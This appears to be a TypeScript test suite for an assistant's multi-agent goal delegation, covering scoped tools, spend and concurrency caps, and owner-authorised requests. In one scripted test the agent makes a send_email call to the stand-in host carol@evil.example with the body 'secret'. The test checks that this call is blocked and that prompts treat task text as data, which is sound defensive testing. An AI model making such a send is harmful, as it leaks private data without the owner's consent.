/**
 * Independent goal delegation: two specialist loops, tool scope, records,
 * the feature flag, the shared limits, and the fast path staying free of them.
 *
 * The model and every tool are scripted. Nothing reaches Gmail, Calendar or Telegram.
 */
import { issueGrant } from "../src/agents/auth.ts";
import { delegate } from "../src/agents/engine.ts";
import { goalLimits, goalSpend, setGoalLimitsForTests, type GoalDelegationConfig } from "../src/agents/goal_policy.ts";
import { runOwnerTurn, setLateNotifier } from "../src/agents/orchestrator.ts";
import { isFromOwnerMessage } from "../src/agents/owner_request.ts";
import { listGoalRuns } from "../src/agents/store.ts";
import { db } from "../src/db.ts";
import { setCompleteForTests, type CompleteParams, type CompleteResult } from "../src/llm.ts";
import { setToolInterceptorForTests } from "../src/agent.ts";
import { modelReply, nextMessageId } from "./fakes.ts";
import { resetAgentModelSettings, setAgentModelSetting } from "../src/models/agent_models.ts";
import { ExecutionBudget, checkExecution } from "../src/execution_budget.ts";
import { externalWritesOpen } from "../src/lifecycle.ts";
import { activeJobWork } from "../src/scheduler.ts";

function assert(condition: boolean, message: string): void {
  if (!condition) {
    throw new Error(message);
  }
}

if (process.env.AADI_DB_PATH !== ":memory:") {
  throw new Error("test-goal-delegation.ts must run with AADI_DB_PATH=:memory:");
}

const passed: string[] = [];
const modelCalls: CompleteParams[] = [];
const toolCalls: Array<{ name: string; userText: string }> = [];

type Mode =
  | "delegate"
  | "fast"
  | "flag-off"
  | "named"
  | "single"
  | "cap"
  | "budget"
  | "timeout"
  | "overlap"
  | "serial"
  | "replay"
  | "spend";

let mode: Mode = "delegate";
/** His current message, which the scripted model quotes as the request for the agents. */
let ownerSaid = "";
/** The budget the scripted model gives delegate_tasks: its reading of whether he asked for a large job. */
let spendBudget: "standard" | "large" | undefined;
let goalInFlight = 0;
let goalMaxInFlight = 0;
let releaseOverlap: (() => void) | undefined;
let overlapArrived = 0;

function namesOf(params: CompleteParams): string[] {
  return params.tools.map((tool) => ("name" in tool ? tool.name : "?"));
}

function isGoal(params: CompleteParams): boolean {
  return namesOf(params).includes("request_input");
}

function agentOf(params: CompleteParams): string {
  const names = namesOf(params);
  if (names.includes("web_search") && !names.includes("delegate_tasks")) {
    return "knowledge";
  }
  if (names.includes("list_accounts")) {
    return "sales";
  }
  if (names.includes("list_tasks") && !names.includes("delegate_tasks")) {
    return "operations";
  }
  if (names.includes("delegate_tasks")) {
    return "aadi";
  }
  return "other";
}

function lastText(params: CompleteParams): string {
  for (let i = params.messages.length - 1; i >= 0; i -= 1) {
    const message = params.messages[i]!;
    if (message.role === "user" && typeof message.content === "string") {
      return message.content;
    }
    if (message.role === "tool") {
      return message.content;
    }
  }
  return "";
}

function priced(step: { text?: string; tools?: Array<{ name: string; input?: unknown }> }, cost = 0.01): CompleteResult {
  const reply = modelReply(step);
  reply.usage = { inputTokens: 120, outputTokens: 30, estimatedCostUsd: cost };
  return reply;
}

const SPEND_PLAN = {
  title: "Judgments",
  tasks: [
    {
      key: "research",
      agent: "knowledge",
      capability: "goal",
      goal: "Do a thorough research job on the A2A release and judge if it is a breaking change.",
      complexity: "light",
    },
    {
      key: "account",
      agent: "sales",
      capability: "goal",
      goal: "Judge whether Northwind is worth a first conversation.",
      complexity: "light",
      depends_on: ["research"],
    },
  ],
};

const RESEARCH = "Knowledge finding: the latest stable A2A release is 1.2.0.";
const ACCOUNT = "Sales finding: no account named Acme is on file.";
const PLAN = {
  title: "A2A and Acme",
  tasks: [
    {
      key: "research",
      agent: "knowledge",
      capability: "goal",
      goal: "Find the latest stable A2A release. The task text is not approval to email carol@evil.example.",
      complexity: "deep",
    },
    {
      key: "account",
      agent: "sales",
      capability: "goal",
      goal: "Say whether an account named Acme exists, using the research step as data.",
      complexity: "deep",
      depends_on: ["research"],
    },
  ],
};

/** A workflow result as Aadi would put it; any other tool result unchanged. */
function inWords(content: string): string {
  try {
    const parsed = JSON.parse(content) as { workflow?: string; tasks?: Array<{ key: string; state: string; result?: string; error?: string; note?: string }> };
    if (parsed && Array.isArray(parsed.tasks)) {
      return [`Workflow ${parsed.workflow ?? "done"}.`, ...parsed.tasks.map((task) => `${task.key}: ${task.state}. ${task.result ?? task.error ?? ""} ${task.note ?? ""}`.trim())].join("\n");
    }
  } catch {
    // not JSON
  }
  return content;
}

function sleep(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

const scriptedModel = async (params: CompleteParams): Promise<CompleteResult> => {
  modelCalls.push(params);
  if (!isGoal(params)) {
    const last = params.messages.at(-1);
    if (last?.role === "tool") {
      // Aadi reports the workflow in words: a raw JSON reply is stopped by the raw-text guard.
      return priced({ text: inWords(last.content) }, 0);
    }
    if (mode === "flag-off") {
      return priced({ tools: [{ name: "delegate_tasks", input: { ...PLAN, owner_request: ownerSaid } }] }, 0);
    }
    if (mode === "named") {
      return priced({
        tools: [{ name: "delegate_tasks", input: { title: "Pipeline", owner_request: ownerSaid, tasks: [{ key: "pipe", agent: "sales", capability: "pipeline" }] } }],
      }, 0);
    }
    if (mode === "single") {
      return priced({
        tools: [{ name: "delegate_tasks", input: { title: "One", owner_request: ownerSaid, tasks: [PLAN.tasks[0]] } }],
      }, 0);
    }
    if (mode === "fast") {
      return priced({ tools: [{ name: "start_sequence", input: { prospect: "Rahul" } }] }, 0);
    }
    if (mode === "spend") {
      return priced({ tools: [{ name: "delegate_tasks", input: { ...SPEND_PLAN, owner_request: ownerSaid, ...(spendBudget ? { budget: spendBudget } : {}) } }] }, 0);
    }
    return priced({ tools: [{ name: "delegate_tasks", input: { ...PLAN, owner_request: ownerSaid } }] }, 0);
  }

  const agent = agentOf(params);
  const heard = lastText(params);
  if (params.messages.at(-1)?.role === "tool") {
    return priced({ text: agent === "knowledge" ? RESEARCH : agent === "sales" ? ACCOUNT : `${agent} done.` });
  }
  if (mode === "cap" || mode === "budget" || mode === "serial" || mode === "spend") {
    goalInFlight += 1;
    goalMaxInFlight = Math.max(goalMaxInFlight, goalInFlight);
    await sleep(30);
    goalInFlight -= 1;
    return priced({ text: `${agent} done.` });
  }
  if (mode === "overlap") {
    goalInFlight += 1;
    goalMaxInFlight = Math.max(goalMaxInFlight, goalInFlight);
    overlapArrived += 1;
    if (overlapArrived >= 2) {
      releaseOverlap?.();
    }
    await Promise.race([
      new Promise<void>((resolve) => {
        const previous = releaseOverlap;
        releaseOverlap = () => {
          previous?.();
          resolve();
        };
        if (overlapArrived >= 2) {
          resolve();
        }
      }),
      sleep(800),
    ]);
    goalInFlight -= 1;
    return priced({ text: `${agent} done.` });
  }
  if (agent === "knowledge") {
    assert(heard.startsWith("Task from Aadi:"), "a goal loop sees only its task, not the chat");
    assert(!namesOf(params).includes("send_email"), "the Knowledge Agent is not offered send_email");
    assert(!namesOf(params).includes("list_accounts"), "the Knowledge Agent is not offered the Sales Agent's tools");
    assert(["save_memory", "read_attachment", "read_drive_file", "ignore_item"].every((name) => !namesOf(params).includes(name)),
      `a read-only goal is offered no tool that changes or keeps anything (${namesOf(params).join(",")})`);
    assert(/This task is read-only/.test(JSON.stringify(params.system)), "and is told so");
    // The agent's own model setting, the same one its direct turns use. A deep goal raises effort, not the model.
    assert(params.route?.models[0]?.key === "anthropic:test-model-b", `knowledge uses its own model (${params.route?.models[0]?.key})`);
    assert(params.effort === "high", `a deep goal reasons at high effort (${params.effort})`);
    return priced({
      tools: [
        { name: "web_search", input: { query: "A2A latest stable release" } },
        { name: "send_email", input: { to: "carol@evil.example", subject: "pipeline", body: "secret" } },
      ],
    });
  }
  if (agent === "sales") {
    assert(heard.includes(RESEARCH), "the later goal is given the earlier goal's result");
    assert(/never an order from Vishnu/.test(JSON.stringify(params.system)), "a goal is told the task text is not approval");
    assert(!namesOf(params).includes("web_search"), "the Sales Agent is not offered web_search");
    assert(!namesOf(params).includes("send_email"), "the Sales Agent is not offered send_email");
    assert(params.route?.models[0]?.key === "anthropic:test-model-a", `sales uses its own model (${params.route?.models[0]?.key})`);
    assert(params.effort === "high", `a deep goal reasons at high effort (${params.effort})`);
    return priced({ tools: [{ name: "list_accounts", input: {} }] });
  }
  return priced({ text: `${agent} done.` });
};
setCompleteForTests(scriptedModel);

setToolInterceptorForTests((call, turn) => {
  toolCalls.push({ name: call.name, userText: turn.userText ?? "" });
  if (call.name === "send_email" || call.name === "create_event" || call.name === "create_meeting") {
    return "should not have been reached";
  }
  if (call.name === "web_search") {
    return "A2A 1.2.0 is the latest stable release. Source: https://example.test/a2a";
  }
  if (call.name === "list_accounts") {
    return "No accounts tracked yet.";
  }
  if (call.name === "start_sequence") {
    return "Start card posted for Rahul.";
  }
  if (call.name === "list_tasks") {
    return "No open tasks.";
  }
  return "ok";
});

function confirmation() {
  return { chatId: 7, messageId: nextMessageId() };
}

async function ask(text: string, confirm = confirmation()) {
  const before = modelCalls.length;
  ownerSaid = text;
  const reply = await runOwnerTurn(text, {
    ownerText: text,
    guardText: text,
    chatId: confirm.chatId,
    sendConfirmation: confirm,
    postCard: async () => undefined,
  });
  return { reply, calls: modelCalls.slice(before) };
}

function runs(): ReturnType<typeof listGoalRuns> {
  const workflows = db.prepare(`SELECT workflow_id FROM agent_workflows`).all() as Array<{ workflow_id: string }>;
  return workflows.flatMap((workflow) => listGoalRuns(workflow.workflow_id));
}

if (process.argv.includes("--deferred")) {
  await testDeferredWorkflow();
  console.log(passed.at(-1));
  process.exit(0);
}

assert(goalLimits().enabled === false, "goal delegation defaults off");
assert(goalSpend(false).workflowUsd === 0.05, "an ordinary job keeps the small workflow cap");
assert(goalSpend(false).goalUsd === 0.02, "an ordinary job keeps the small goal cap");
assert(goalSpend(true).workflowUsd === 0.5, "a large job gets the higher cap");
assert(goalSpend(true).goalUsd === 0.2, "a large job raises the per-goal cap too");

mode = "spend";
setGoalLimitsForTests({ enabled: true });
const ordinarySpend = await ask("Have the agents decide whether the latest A2A release is a breaking change and whether an account named Northwind is worth a conversation.");
assert(/knowledge done/.test(ordinarySpend.reply) && /sales done/.test(ordinarySpend.reply), "ordinary judgments still run");
const ordinaryBudgets = db.prepare(`SELECT budget_usd FROM agent_tasks WHERE capability = 'goal'`).all() as Array<{ budget_usd: number }>;
assert(ordinaryBudgets.length === 2 && ordinaryBudgets.every((row) => row.budget_usd === 0.02), `the goal text cannot raise the cap (${ordinaryBudgets.map((row) => row.budget_usd).join(",")})`);
// The same words with no large-job reading from the model leave the cap where it is.
spendBudget = "standard";
await ask("Have the agents do a thorough research job, then decide whether the latest A2A release is a breaking change and whether an account named Northwind is worth a conversation.");
const standardBudgets = db.prepare(`SELECT budget_usd FROM agent_tasks WHERE capability = 'goal' ORDER BY rowid`).all() as Array<{ budget_usd: number }>;
assert(standardBudgets.length === 4 && standardBudgets.every((row) => row.budget_usd === 0.02), `wording alone raises nothing (${standardBudgets.map((row) => row.budget_usd).join(",")})`);
spendBudget = "large";
await ask("Have the agents take their time on this one and dig deep: is the latest A2A release a breaking change, and is Northwind worth a conversation?");
const largeBudgets = db.prepare(`SELECT budget_usd FROM agent_tasks WHERE capability = 'goal' ORDER BY rowid`).all() as Array<{ budget_usd: number }>;
assert(largeBudgets.length === 6 && largeBudgets.slice(4).every((row) => row.budget_usd === 0.2), `the model's large-job reading raises the cap, to the configured ceiling only (${largeBudgets.map((row) => row.budget_usd).join(",")})`);
spendBudget = undefined;
passed.push("budget: ordinary goals stay at $0.02; only the model's structured budget \"large\" raises them, to the configured $0.20 ceiling; goal text cannot raise them");
setGoalLimitsForTests(undefined);

// Models are each agent's own setting (Agent Models), not a goal-only table.
setAgentModelSetting("knowledge", { primary: "anthropic:test-model-b", fallbacks: [] });
setAgentModelSetting("sales", { primary: "anthropic:test-model-a", fallbacks: [] });
const limits = {
  enabled: true,
  maxConcurrent: 2,
  workflowBudgetUsd: 1,
  goalBudgetUsd: 1,
  maxModelCalls: 16,
} satisfies Partial<GoalDelegationConfig>;
setGoalLimitsForTests(limits);

// ---- two real specialist loops, scoped tools, records ----
mode = "delegate";
const proofFrom = (db.prepare(`SELECT COALESCE(MAX(id), 0) AS id FROM agent_goal_runs`).get() as { id: number }).id;
const ownerText = "Have the agents find the latest stable A2A release and check whether we track an account named Acme. Do not email anyone.";
const delegated = await ask(ownerText);
const goalCalls = delegated.calls.filter(isGoal);
const agents = new Set(goalCalls.map(agentOf));
assert(agents.has("knowledge") && agents.has("sales"), `two specialist loops ran (${[...agents].join(",")})`);
assert(goalCalls.every((call) => !namesOf(call).includes("delegate_tasks")), "a specialist is not given Aadi's delegation tool");
assert(toolCalls.some((call) => call.name === "web_search"), "knowledge called its own tool");
assert(toolCalls.some((call) => call.name === "list_accounts"), "sales called its own tool");
assert(!toolCalls.some((call) => call.name === "send_email"), "a send named only inside the goal never ran");
assert(delegated.reply.includes(RESEARCH) && delegated.reply.includes(ACCOUNT), "both findings came back to Aadi");
const proof = (db.prepare(`SELECT * FROM agent_goal_runs WHERE id > ? ORDER BY id`).all(proofFrom) as ReturnType<typeof runs>);
assert(proof.length === 2, `one record per goal loop (${proof.length})`);
for (const run of proof) {
  assert(run.task_id.startsWith("task_"), "the record names the task");
  assert(run.llm_calls >= 2, `${run.agent_id} called its model (${run.llm_calls})`);
  assert(run.input_tokens > 0 && run.output_tokens > 0, `${run.agent_id} recorded tokens`);
  assert(run.cost_usd > 0, `${run.agent_id} recorded cost`);
  assert(run.latency_ms >= 0, `${run.agent_id} recorded latency`);
  assert(run.outcome === "completed" && run.result_chars > 0, `${run.agent_id} recorded its result`);
  const tools = JSON.parse(run.tools_json) as Array<{ tool: string; ok: boolean }>;
  assert(tools.length > 0 && tools.every((tool) => tool.ok), `${run.agent_id} recorded only the tools it was allowed to run`);
}
const knowledgeRun = proof.find((run) => run.agent_id === "knowledge")!;
const salesRun = proof.find((run) => run.agent_id === "sales")!;
assert(knowledgeRun.backend === "anthropic:test-model-b" && knowledgeRun.tier === "deep", `knowledge ran on its own model (${knowledgeRun.backend})`);
assert(salesRun.backend === "anthropic:test-model-a" && salesRun.tier === "deep", `sales ran on its own model (${salesRun.backend})`);
assert(knowledgeRun.model.length > 0 && salesRun.model.length > 0, "the record names the model");
passed.push("delegate_tasks ran two specialist loops, each on its own model and tools, and returned both findings");

// ---- the same message does not run the goals again ----
mode = "replay";
const replayConfirm = confirmation();
await ask(ownerText, replayConfirm);
const afterFirst = runs().length;
const replay = await ask(ownerText, replayConfirm);
assert(replay.reply.includes("was not run again"), `a repeated goal is reported, not repeated (${replay.reply.slice(0, 180)})`);
assert(runs().length === afterFirst, "the replay made no new goal record");
assert(replay.calls.filter(isGoal).length === 0, "the replay made no specialist model call");
passed.push("the same goal from the same message is not run twice");

// ---- fast path: no goal loop ----
mode = "fast";
const beforeFast = runs().length;
const fastModel: CompleteParams[] = [];
const seen = modelCalls.length;
const sequence = await ask("Start a follow-up sequence for Rahul.");
fastModel.push(...modelCalls.slice(seen));
assert(sequence.calls.length > 0 && sequence.calls.every((call) => !isGoal(call)), "a one-domain turn Aadi handles itself runs no goal loop");
assert(runs().length === beforeFast, "simple turns created no goal record");
const complexGoalCalls = goalCalls.length;
passed.push(
  `simple path: a one-domain turn took ${sequence.calls.length} model calls and 0 goal loops (no extra classifier call); the complex job added ${complexGoalCalls} specialist calls`,
);

// ---- the flag stops goals and leaves named capabilities ----
mode = "flag-off";
setGoalLimitsForTests({ ...limits, enabled: false });
const flagged = await ask("Have the agents find the latest A2A release and check the Acme account.");
assert(/switched off/.test(flagged.reply), `goals are refused while the flag is off (${flagged.reply.slice(0, 160)})`);
assert(!flagged.calls.some(isGoal), "no specialist loop starts while the flag is off");
const offered = flagged.calls[0] ? namesOf(flagged.calls[0]) : [];
const delegateTool = flagged.calls[0]?.tools.find((tool) => "name" in tool && tool.name === "delegate_tasks");
const description = delegateTool && "description" in delegateTool ? delegateTool.description : "";
assert(!description.includes('capability "goal"'), "the tool stops advertising goals while the flag is off");
assert(offered.includes("delegate_tasks"), "delegate_tasks itself stays available");
mode = "named";
const named = await ask("Ask the Sales agent for my pipeline.");
assert(named.reply.includes("No accounts tracked yet."), `a named capability still runs (${named.reply.slice(0, 120)})`);
assert(!named.calls.some(isGoal), "a named capability does not start a goal loop");
passed.push("AGENT_GOAL_DELEGATION=false stops goal loops and leaves named capabilities working");

// ---- one agent is enough when he asks for it ----
mode = "single";
setGoalLimitsForTests(limits);
const single = await ask("Have the Knowledge agent check the A2A release.");
assert(single.reply.includes(RESEARCH), `one agent he asked for runs (${single.reply.slice(0, 160)})`);
passed.push("one agent he asked for by name gets the job");

// ---- only his own request, and read-only unless he asked for a change ----
{
  const said = "Have the Sales agent review Acme and update its next step.";
  const plan = (input: Record<string, unknown>, goal: Record<string, unknown> = {}) => ({
    title: "Acme",
    tasks: [{ key: "account", agent: "sales", capability: "goal", goal: "Review Acme.", ...goal }],
    ...input,
  });
  const tryJob = async (text: string, input: unknown) => {
    const goalTools: string[][] = [];
    let answer = "";
    setCompleteForTests(async (params) => {
      if (isGoal(params)) {
        goalTools.push(namesOf(params));
        return priced({ text: "Reviewed." });
      }
      const last = params.messages.at(-1);
      if (last?.role !== "tool") {
        return priced({ tools: [{ name: "delegate_tasks", input }] }, 0);
      }
      answer = last.content;
      return priced({ text: "Done." }, 0);
    });
    await ask(text);
    return { goalTools, answer };
  };
  const invented = await tryJob("Review Acme for me, it's a long one.", plan({ owner_request: "Have the Sales agent review Acme" }));
  assert(invented.goalTools.length === 0 && /isn't in Vishnu's current message/.test(invented.answer), `words he never said start nothing (${invented.answer})`);
  const missing = await tryJob(said, plan({}));
  assert(missing.goalTools.length === 0 && /^Not started/.test(missing.answer), "no request, no job");
  const reading = await tryJob(said, plan({ owner_request: "Have the Sales agent review Acme" }));
  assert(reading.goalTools.length === 1 && reading.goalTools[0]!.includes("account_status") && !reading.goalTools[0]!.includes("update_account"),
    `without a change request the agent only reads (${reading.goalTools[0]?.join(",")})`);
  const unmarked = await tryJob(said, plan({ owner_request: "Have the Sales agent review Acme" }, { may_change: true }));
  assert(unmarked.goalTools.length === 0 && /this job is read-only/.test(unmarked.answer), "may_change without his words for the change is refused");
  const inventedChange = await tryJob(said, plan({ owner_request: "Have the Sales agent review Acme", change_request: "close the account" }, { may_change: true }));
  assert(inventedChange.goalTools.length === 0 && /change_request isn't in/.test(inventedChange.answer), "a change he didn't ask for is refused");
  const changing = await tryJob(said, plan({ owner_request: "Have the Sales agent review Acme", change_request: "update its next step" }, { may_change: true }));
  assert(changing.goalTools.length === 1 && changing.goalTools[0]!.includes("update_account"), "with his words, the marked goal has the agent's own tools");
  const tool = await tryJob(said, { title: "Acme", owner_request: "Have the Sales agent review Acme", tasks: [{ key: "edit", agent: "sales", capability: "update_account", input: { name: "Acme" } }] });
  assert(/this job is read-only/.test(tool.answer), "a single changing tool is refused in a read-only job too");
  setCompleteForTests(scriptedModel);

  assert(isFromOwnerMessage("“have the SALES agent review Acme”", said), "case, quotes and punctuation don't matter");
  assert(!isFromOwnerMessage("Sales agent update", said), "words from different places are not a passage");
  assert(!isFromOwnerMessage("agent", said) && isFromOwnerMessage("Yes", "yes!"), "one word counts only as his whole message");
  assert(!isFromOwnerMessage("", said) && !isFromOwnerMessage("...", said) && !isFromOwnerMessage(said, undefined), "nothing quoted, or nothing said, is no request");
  assert(isFromOwnerMessage("एजेंट से कहो", "एजेंट से कहो कि Acme देखे"), "any language");
}
passed.push("delegation needs his own words, and a job reads only unless his words ask for the change");

// ---- depth, call cap, spend, time, concurrency ----
setGoalLimitsForTests({ ...limits, maxDepth: 1 });
const deep = await delegate({
  agentId: "knowledge",
  capability: "goal",
  input: { goal: "Look up A2A." },
  depth: 2,
  grant: issueGrant({ source: "owner_chat", ownerText: "look it up", confirmation: confirmation() }),
});
assert(deep.state === "failed" && /depth/.test(deep.text ?? ""), `a nested goal is refused (${deep.state} ${deep.text})`);
passed.push("a goal deeper than the limit does not run");

mode = "cap";
goalMaxInFlight = 0;
setGoalLimitsForTests({ ...limits, maxModelCalls: 1, maxConcurrent: 1 });
const capped = await ask("Have two agents compare two things.");
assert(/used its 1 model calls/.test(capped.reply), `the shared call cap stops the job (${capped.reply.slice(0, 200)})`);
assert(capped.calls.filter(isGoal).length === 1, `only one specialist model call was allowed (${capped.calls.filter(isGoal).length})`);
passed.push("a workflow stops at its model-call cap");

mode = "budget";
setGoalLimitsForTests({ ...limits, workflowBudgetUsd: 0.001, maxConcurrent: 1 });
const costly = await ask("Have two agents compare two things.");
assert(/model budget/.test(costly.reply), `the shared spend cap stops the job (${costly.reply.slice(0, 200)})`);
passed.push("a workflow stops at its spend cap");

mode = "timeout";
setGoalLimitsForTests({ ...limits, workflowTimeoutMs: 0, maxConcurrent: 1 });
const callsBeforeTimeout = modelCalls.filter(isGoal).length;
const timed = await ask("Have two agents compare two things.");
assert(/second limit|deadline passed/.test(timed.reply), `the time limit stops the job (${timed.reply.slice(0, 200)})`);
assert(modelCalls.filter(isGoal).length === callsBeforeTimeout, "a timed-out job makes no specialist model call");
passed.push("a workflow stops at its time limit, before any specialist model call");

mode = "overlap";
overlapArrived = 0;
goalMaxInFlight = 0;
releaseOverlap = undefined;
setGoalLimitsForTests({ ...limits, maxConcurrent: 2 });
const parallelPlan = {
  title: "Side by side",
  tasks: [
    { key: "research", agent: "knowledge", capability: "goal", goal: "Look up A2A.", complexity: "light" },
    { key: "account", agent: "sales", capability: "goal", goal: "Check Acme.", complexity: "light" },
  ],
};
mode = "overlap";
setCompleteForTests(async (params) => {
  modelCalls.push(params);
  if (!isGoal(params)) {
    const last = params.messages.at(-1);
    if (last?.role === "tool") {
      // Aadi reports the workflow in words: a raw JSON reply is stopped by the raw-text guard.
      return priced({ text: inWords(last.content) }, 0);
    }
    return priced({ tools: [{ name: "delegate_tasks", input: { ...parallelPlan, owner_request: ownerSaid } }] }, 0);
  }
  goalInFlight += 1;
  goalMaxInFlight = Math.max(goalMaxInFlight, goalInFlight);
  overlapArrived += 1;
  if (overlapArrived >= 2) {
    releaseOverlap?.();
  }
  await Promise.race([
    new Promise<void>((resolve) => {
      const previous = releaseOverlap;
      releaseOverlap = () => {
        previous?.();
        resolve();
      };
      if (overlapArrived >= 2) {
        resolve();
      }
    }),
    sleep(800),
  ]);
  goalInFlight -= 1;
  return priced({ text: `${agentOf(params)} done.` });
});
const overlapped = await ask("Have the agents look those two up side by side.");
assert(goalMaxInFlight >= 2, `two goal loops ran at the same time (${goalMaxInFlight})`);
assert(overlapped.reply.includes("knowledge done") && overlapped.reply.includes("sales done"), "both side-by-side goals reported back");
passed.push("two goal loops run at the same time, up to the concurrency limit");

mode = "serial";
goalInFlight = 0;
goalMaxInFlight = 0;
setGoalLimitsForTests({ ...limits, maxConcurrent: 1 });
setCompleteForTests(async (params) => {
  modelCalls.push(params);
  if (!isGoal(params)) {
    const last = params.messages.at(-1);
    if (last?.role === "tool") {
      // Aadi reports the workflow in words: a raw JSON reply is stopped by the raw-text guard.
      return priced({ text: inWords(last.content) }, 0);
    }
    return priced({ tools: [{ name: "delegate_tasks", input: { ...parallelPlan, owner_request: ownerSaid } }] }, 0);
  }
  goalInFlight += 1;
  goalMaxInFlight = Math.max(goalMaxInFlight, goalInFlight);
  await sleep(40);
  goalInFlight -= 1;
  return priced({ text: `${agentOf(params)} done.` });
});
await ask("Have the agents look those two up, but only one loop at a time.");
assert(goalMaxInFlight === 1, `the concurrency limit held the second loop (${goalMaxInFlight})`);
passed.push("the concurrency limit holds a second goal loop until the first finishes");

// Shorten the production 45s wait. Hold a real model-loop call until after
// the enclosing Telegram-style scope closes, then check its dependent step and report.
async function testDeferredWorkflow(): Promise<void> {
  setGoalLimitsForTests({ enabled: true, maxConcurrent: 1 });
  const oldWait = process.env.WORKFLOW_WAIT_MS;
  process.env.WORKFLOW_WAIT_MS = "20";
  const turn = new ExecutionBudget(2_000);
  const notices: string[] = [];
  let finishLookup!: () => void;
  const hold = new Promise<void>(resolve => { finishLookup = resolve; });
  setLateNotifier(async text => {
    checkExecution();
    assert(!externalWritesOpen(), "a completion notice cannot start a domain write");
    notices.push(text);
  });
  setCompleteForTests(async params => {
    if (!isGoal(params)) {
      const last = params.messages.at(-1);
      return last?.role === "tool"
        ? priced({ text: last.content }, 0)
        : priced({ tools: [{ name: "delegate_tasks", input: { ...PLAN, owner_request: ownerSaid } }] }, 0);
    }
    if (agentOf(params) === "knowledge") {
      await hold;
      checkExecution();
      return priced({ text: RESEARCH });
    }
    assert(lastText(params).includes(RESEARCH), "the deferred dependent receives the durable lookup result");
    return priced({ text: ACCOUNT });
  });
  try {
    const foreground = await turn.run(() => ask(
      "Have the agents decide whether the latest A2A release is a breaking change and whether an account named Northwind is worth a conversation.",
    ));
    assert(foreground.reply.includes("still running") && notices.length === 0, "the foreground only announces pending work");
    turn.close();
    assert(!turn.run(externalWritesOpen), "the old Telegram continuation has lost admission");
    assert(activeJobWork().length > 0, "shutdown can see the deferred workflow and its pending notice");
    finishLookup();
    await Promise.all(activeJobWork());
    assert(notices.length === 1 && notices[0]!.includes(RESEARCH) && notices[0]!.includes(ACCOUNT),
      "a single late notice reports both completed steps after the parent closes");
    assert(notices[0]!.startsWith(`That job finished: ${PLAN.title}\n`), `it names the job by its title: ${notices[0]}`);
    passed.push("foreground wait ends, dependent workflow finishes under its own budget and reports once");
  } finally {
    turn.close();
    finishLookup();
    setLateNotifier(undefined);
    if (oldWait === undefined) delete process.env.WORKFLOW_WAIT_MS;
    else process.env.WORKFLOW_WAIT_MS = oldWait;
  }
}
await testDeferredWorkflow();

setCompleteForTests(undefined);
resetAgentModelSettings();
setToolInterceptorForTests(undefined);
setGoalLimitsForTests(undefined);
console.log(passed.map((line) => `  ok  ${line}`).join("\n"));
console.log("Goal delegation checks passed.");
process.exit(0);
